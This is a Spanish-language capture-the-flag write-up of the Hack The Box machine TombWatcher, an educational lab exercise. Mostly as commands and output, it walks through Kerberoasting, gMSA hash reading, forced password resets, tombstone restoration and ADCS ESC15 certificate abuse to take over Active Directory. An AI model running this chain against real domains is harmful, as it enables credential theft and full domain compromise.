---
creator: nohh022
pubDatetime: 2026-12-04T01:00:00Z
title: TombWatcher HTB
slug: tombwatcher-htb
platform: HTB
ogImage: ../../assets/images/htb/tombwatcher/tombwatcher.jpg
featured: false
tags:
  - windows server 
  - active directory
  - bloodhound
  - tombstone
  - esc15
description:
  Write up de la máquina TombWatcher de la plataforma Hack The Box (HTB)
---

## Información General

![logo](../../assets/images/htb/tombwatcher/tombwatcher.jpg)

## Table of contents

## Enumeración

La máquina TombWatcher tiene la ip **10.129.232.167**  

Disponemos de las credenciales **henry** : **H3nry_987TGV!**

### Descubrimiento de Puertos

Vamos a empezar enumerando todos los puertos abiertos de la máquina, así como los servicios y las versiones que se están ejecutando en ellos mediante la herramienta **nmap**.

```bash
nmap -sS -p- --open -sCV --min-rate 5000 -n -Pn 10.129.232.167

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 20XX-XX-XX XX:XX:XXZ)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
|_ssl-date: 20XX-XX-XXTXX:XX:XX+XX:XX; +3h00m00s from scanner time.
445/tcp   open  microsoft-ds?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
|_ssl-date: 20XX-XX-XXTXX:XX:XX+XX:XX; +Xh00m00s from scanner time.
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)
|_ssl-date: 20XX-XX-XXTXX:XX:XX+XX:XX; +Xh00m00s from scanner time.
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49666/tcp open  msrpc         Microsoft Windows RPC
49695/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49698/tcp open  msrpc         Microsoft Windows RPC
49716/tcp open  msrpc         Microsoft Windows RPC
49735/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 20XX-XX-XXTXX:XX:XX
|_  start_date: N/A
|_clock-skew: mean: 3h00m00s, deviation: 0s, median: 3h00m00s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
```

### Sincronización horario Windows Server

En el análisis de **nmap** observamos un **clock-skew**, es decir, hay un desfase entre la hora del Windows Server y la de nuestra máquina. Para solucionarlo, deshabilitamos la sincronización automática con **timedatectl** y sincronizamos la hora con el Windows Server mediante **rdate**.

```bash
sudo timedatectl set-ntp off
sudo rdate -n 10.129.232.167
```

### Samba

Agregamos la ip de la máquina junto con los dominios DC01.tombwatcher.htb y tombwatcher.htb a nuestro **/etc/hosts**.

```bash
echo '10.129.232.167 DC01.tombwatcher.htb tombwatcher.htb' | tee -a /etc/hosts
```

Empleamos **NetExec** para validar en el servicio de Samba las credenciales que se nos proporcionan.

```bash
nxc smb tombwatcher.htb -u 'henry' -p 'H3nry_987TGV!'
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV! 
```

Son válidas. Por lo tanto, vamos a enumerar los directorios de samba.

```bash
nxc smb tombwatcher.htb -u 'henry' -p 'H3nry_987TGV!' --shares
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV! 
SMB         10.129.232.167  445    DC01             [*] Enumerated shares
SMB         10.129.232.167  445    DC01             Share           Permissions     Remark
SMB         10.129.232.167  445    DC01             -----           -----------     ------
SMB         10.129.232.167  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.232.167  445    DC01             C$                              Default share
SMB         10.129.232.167  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.232.167  445    DC01             NETLOGON        READ            Logon server share 
SMB         10.129.232.167  445    DC01             SYSVOL          READ            Logon server share 
```

Tenemos los directorios por defecto, por lo que vamos a enumerar los usuarios.

```bash
nxc smb tombwatcher.htb -u 'henry' -p 'H3nry_987TGV!' --users 
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV! 
SMB         10.129.232.167  445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.129.232.167  445    DC01             Administrator                 2025-04-25 14:56:03 0       Built-in account for administering the computer/domain 
SMB         10.129.232.167  445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.129.232.167  445    DC01             krbtgt                        2024-11-16 00:02:28 0       Key Distribution Center Service Account 
SMB         10.129.232.167  445    DC01             Henry                         2025-05-12 15:17:03 0        
SMB         10.129.232.167  445    DC01             Alfred                        2025-05-12 15:17:03 0        
SMB         10.129.232.167  445    DC01             sam                           2025-05-12 15:17:03 0        
SMB         10.129.232.167  445    DC01             john                          2025-05-19 13:25:10 0        
SMB         10.129.232.167  445    DC01             [*] Enumerated 7 local users: TOMBWATCHER
```

Descubrimos a los usuarios **alfred**, **sam** y **john**.

### BloodHound

Como no disponemos de demasiada información, vamos a utilizar **bloodhound-python** para recopilar información sobre las estructura del **Active Directory** (**AD**).

```bash
bloodhound-python -d 'tombwatcher.htb' -u 'henry' -p 'H3nry_987TGV!' -ns 10.129.232.167 -c all --zip
```

Esto nos genera un archivo **.zip** que subimos a **BloodHound** para visualizar gráficamente las relaciones entre los objectos del domino, así como, los **DACL** y **ACE**.

Tras revisar **BloodHound**, encontramos una ruta para convertirnos en el usuario **john** desde nuestro usuario **henry**.

![bloodhound-path](../../assets/images/htb/tombwatcher/bloodhound-path.jpg)

**John** pertenece al grupo **Remote Management Users**, por lo que con él podremos acceder al servicio de **Winrm**.

![john-member-of](../../assets/images/htb/tombwatcher/john-member-of.jpg)


## Movimiento Lateral
### Henry --> Alfred (WriteSPN)

El usuario **henry** dispone del permiso **WriteSPN** sobre **alfred**. Este permiso permite modificar el atributo **ServicePrincipalName** (**SPN**) de otro objeto.

Para abusar de él, vamos a emplear **targetedKerberoast** del repositorio de Github del usuario **ShutdownRepo**:

- https://github.com/ShutdownRepo/targetedKerberoast

Este script añade un **SPN** al usuario **alfred** y posteriormente, solicita un **Ticket-Granting Server** (**TGS**) de **Kerberos** que contiene el hash de la contraseña del usuario.

Empleamos **targetedKerberoast** y obtenemos el hash de alfred.

```bash
python3 targetedKerberoast.py -v -d 'tombwatcher.htb' -u 'henry' -p 'H3nry_987TGV!'          

[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[VERBOSE] SPN added successfully for (Alfred)
[+] Printing hash for (Alfred)
$krb5tgs$23$*Alfred$TOMBWATCHER.HTB$tombwatcher.htb/Alfred*$1c1e7354e1bb4da163a85a...<SNIP>...97041e3dd
[VERBOSE] SPN removed successfully for (Alfred)
```

Guardamos todo el hash en un archivo y usamos **John The Ripper** junto con el diccionario **rockyou.txt** para romperlo.

```bash
john alfred-hash.txt --wordlist=/usr/share/wordlists/rockyou.txt 
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS-REP etype 23 [MD4 HMAC-MD5 RC4])
basketball       (?)     
Session completed
```

Obtenemos la contraseña en texto plano de alfred, ahora comprobamos su validez con **NetExec**.

```bash
nxc smb tombwatcher.htb -u 'alfred' -p 'basketball'     
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\alfred:basketball 
```

### Alfred --> Infrastructure Group (AddSelf)

**Alfred** posee el permiso **AddSelf** sobre el grupo Infrastructure. Este permiso permite al usuario añadirse a él mismo a ese grupo.

Por lo tanto, mediante **bloodyad** agregamos a alfred al grupo Infrastructure.

```bash
bloodyad --host '10.129.232.167' -d 'tombwatcher.htb' -u 'alfred' -p 'basketball' add groupMember "Infrastructure" 'alfred'  
```

### Infrasctruture Group --> Ansible_dev$ (ReadGMSAPassword)

EL grupo Infrastructure posee el permiso **ReadGMSAPassword** sobre el usuario ansible_dev$. Con este permiso podemos leer la contraseña de una cuenta de servicio administrada de grupo (**gMSA**).

Como el usuario alfred ya es miembro del grupo Infrastructure, podemos aprovechar este permiso y leer el NTLM hash de ansible_dev$.

```bash
nxc ldap tombwatcher.htb -u 'alfred' -p 'basketball' --gmsa                                                                  
LDAP        10.129.232.167  389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:tombwatcher.htb) (signing:None) (channel binding:Never) 
LDAP        10.129.232.167  389    DC01             [+] tombwatcher.htb\alfred:basketball 
LDAP        10.129.232.167  389    DC01             [*] Getting GMSA Passwords
LDAP        10.129.232.167  389    DC01             Account: ansible_dev$         NTLM: 49ac0e043f08822a1d5ac558277e1cfb     PrincipalsAllowedToReadPassword: Infrastructure
```

Utilizamos el NTLM hash de ansible_dev$ para realizar un **Pass The Hash** (**PTH**) en **NetExec** y verificar su validez.

```bash
nxc smb tombwatcher.htb -u 'ansible_dev$' -H '49ac0e043f08822a1d5ac558277e1cfb'
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\ansible_dev$:49ac0e043f08822a1d5ac558277e1cfb 
```

### Ansible_dev$ --> Sam (ForgeChangePassword)

Ansible_dev$ tiene el permiso **ForceChangePassword** sobre sam. Con este permiso podemos modificar la contraseña de este usuario.

Usamos **bloodyad** para cambiar la contraseña de sam.

```bash
bloodyad --host '10.129.232.167' -d 'tombwatcher.htb' -u 'ansible_dev$' -p ':49ac0e043f08822a1d5ac558277e1cfb' set password 'sam' 'Test1234!'
```

Una vez hecho, comprobamos la nueva contraseña.

```bash
nxc smb tombwatcher.htb -u 'sam' -p 'Test1234!'                   

SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\sam:Test1234! 
```

### Sam --> John (WriteOwner)

Sam posee el permiso **WriteOwner** sobre john. Este permiso permite cambiar al propietario de un objeto.

Convertimos a sam en propietario del objeto john. A continuación, le concedemos el permiso GenericAll sobre john, que proporciona control total sobre dicho objeto. Una vez obtenidos estos permisos, ya podemos modificar la contraseña de john.

```bash
bloodyad --host '10.129.232.167' -d 'tombwatcher.htb' -u 'sam' -p 'Test1234!' set owner john sam

bloodyad --host '10.129.232.167' -d 'tombwatcher.htb' -u 'sam' -p 'Test1234!' add genericAll john sam

bloodyad --host '10.129.232.167' -d 'tombwatcher.htb' -u 'sam' -p 'Test1234!' set password john 'Test1234!'
```

Comprobamos que la nueva contraseña de john es válida.

```bash
nxc smb tombwatcher.htb -u 'john' -p 'Test1234!'
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\john:Test1234! 

nxc winrm tombwatcher.htb -u 'john' -p 'Test1234!'
WINRM       10.129.232.167  5985   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:tombwatcher.htb) 
WINRM       10.129.232.167  5985   DC01             [+] tombwatcher.htb\john:Test1234! (Pwn3d!)
```

Accedemos al servicio **Winrm** con las credenciales de **john**.

```powershell
evil-winrm -i tombwatcher.htb -u john -p 'Test1234!' 
                                       
PS C:\Users\john\Documents> dir ../Desktop
    Directory: C:\Users\john\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/3/2026   6:42 PM             34 user.txt
```

### John --> Cert_admin (GenericAll)

Revisamos los **tombstones**, que representan el estado en el que permanece un objeto después de haber sido eliminado en un AD antes de desaparecer por completo, es decir, al borrar un objeto en AD no se borra directamente, sino que se genera un tombstone que permanecerá activo durante un tiempo determinada.

Estos objetos poseen un atributo `isDeleted=TRUE`, por lo que listamos los objetos con ese atributo.

```powershell
PS C:\> Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects -Property * | Format-List Name,ObjectGUID,Deleted,DistinguishedName


Name              : Deleted Objects
ObjectGUID        : 34509cb3-2b23-417b-8b98-13f0bd953319
Deleted           : True
DistinguishedName : CN=Deleted Objects,DC=tombwatcher,DC=htb

Name              : cert_admin
                    DEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3
ObjectGUID        : f80369c8-96a2-4a7f-a56c-9c15edd7d1e3
Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3,CN=Deleted Objects,DC=tombwatcher,DC=htb

Name              : cert_admin
                    DEL:c1f1f0fe-df9c-494c-bf05-0679e181b358
ObjectGUID        : c1f1f0fe-df9c-494c-bf05-0679e181b358
Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:c1f1f0fe-df9c-494c-bf05-0679e181b358,CN=Deleted Objects,DC=tombwatcher,DC=htb

Name              : cert_admin
                    DEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf
ObjectGUID        : 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf,CN=Deleted Objects,DC=tombwatcher,DC=htb
```

Observamos como el usuario **cert_admin** ha sido eliminado del AD. Listamos a los usuarios para confirmarlo.

```powershell
PS C:\Users\john\Documents> net users

User accounts for \\
-------------------------------------------------------------------------------
Administrator            Alfred                   Guest
Henry                    john                     krbtgt
sam
```

Vamos a restaurar al usuario cert_admin en el **AD**.

```powershell
PS C:\Users\john\Documents> Restore-ADObject -Identity '938182c3-bf0b-410a-9aaa-45c8e1a02ebf'
PS C:\Users\john\Documents> net users

User accounts for \\
-------------------------------------------------------------------------------
Administrator            Alfred                   cert_admin
Guest                    Henry                    john
krbtgt                   sam
The command completed with one or more errors.
```

El usuario cert_admin ha sido restaurado. A continuación, vamos a enumerar las **ACL** asociadas a su objeto para determinar los permisos del usuario john sobre él.

```powershell
PS C:\Users\john\Documents> $dn = (Get-ADUser -Identity "cert_admin").DistinguishedName
PS C:\Users\john\Documents> (Get-Acl "AD:\$dn").Access | Select-Object IdentityReference, ActiveDirectoryRights, AccessControlType | Format-Table -AutoSiz

IdentityReference                       ActiveDirectoryRights AccessControlType
-----------------     
<SNIP>
TOMBWATCHER\Cert Publishers       ReadProperty, WriteProperty             Allow
TOMBWATCHER\john                                   GenericAll             Allow
<SNIP>
```

John posee el permiso **GenericAll** sobre cert_admin, con este permiso podemos modificar su contraseña.

```bash
bloodyad --host '10.129.232.167' -d 'tombwatcher.htb' -u 'john' -p 'Test1234!' set password cert_admin 'Test1234!'
```

Confirmamos que la nueva contraseña es válida.

```bash
nxc smb tombwatcher.htb -u 'cert_admin' -p 'Test1234!'
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\cert_admin:Test1234!
```

## Escalada de Privilegios
### Administrator

Utilizamos **certipy-ad** para enumerar vulnerabilidades en **Active Directory Certificate Services** (**AD CS**).

**AD CS** es un servicio de Active Directory que permite emitir y gestionar certificados digitales dentro de un dominio.

```bash
certipy-ad find -dc-ip '10.129.232.167' -u 'cert_admin' -p 'Test1234!' -vulnerable -stdout

<SNIP>
  0
    Template Name                       : WebServer
    Display Name                        : Web Server
    Certificate Authorities             : tombwatcher-CA-1
    Enabled                             : True
    <SNIP>
    [+] User Enrollable Principals      : TOMBWATCHER.HTB\cert_admin
    [!] Vulnerabilities
      ESC15                             : Enrollee supplies subject and schema version is 1.
      ESC17                             : Enrollee supplies subject and template allows server authentication.
    [*] Remarks
      ESC15                             : Only applicable if the environment has not been patched. See CVE-2024-49019 or the wiki for more details.
      ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```

Se detecta la vulnerabilidad **ESC15** (**CVE-2024-49019**), también llamada **EKUwu**. Con ella, podemos convertirnos en el usuario Administrator.

**ESC15** aprovecha una característica de AD CS relacionada con el procesamiento de solicitudes de certificados para permitir la inclusión de atributos controlados por el solicitante.

Para explotarla, primero solicitamos un certificado e inyectamos la política de aplicación "Client Authentication" y el UPN del objetivo, en nuestro caso, Administrator.

```bash
certipy-ad req -dc-ip '10.129.232.167' -ca tombwatcher-CA-1 \
 -target-ip '10.129.232.167' -u cert_admin@tombwatcher.htb -p 'Test1234!' \
 -template WebServer -upn Administrator@tombwatcher.htb \
 -application-policies "Client Authentication"       

[*] Requesting certificate via RPC
[*] Request ID is 4
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@tombwatcher.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

A continuación, utilizamos Schannel (LDAPS) para autenticarnos mediante el certificado obtenido y, posteriormente, modificar la contraseña de Administrator.

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.232.167 -ldap-shell                                    

[*] Certificate identities:
[*] SAN UPN: 'Administrator@tombwatcher.htb'
[*] Connecting to 'ldaps://10.129.232.167:636'
[*] Authenticated to '10.129.232.167' as: 'u:TOMBWATCHER\\Administrator'
Type help for list of commands

# whoami
u:TOMBWATCHER\Administrator

# change_password administrator Test1234!
Got User DN: CN=Administrator,CN=Users,DC=tombwatcher,DC=htb
Attempting to set new password of: Test1234!
Password changed successfully!
``` 

Por último, nos conectamos al servicio **Winrm** como el usuario Administrator usando la nueva contraseña que le hemos establecido.

```bash
evil-winrm -i tombwatcher.htb -u administrator -p 'Test1234!'
                                        
Info: Connection successful
PS C:\Users\Administrator\Documents> whoami
tombwatcher\administrator
PS C:\Users\Administrator\Documents> dir ../Desktop

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/3/2026   6:42 PM             34 root.txt
``` 
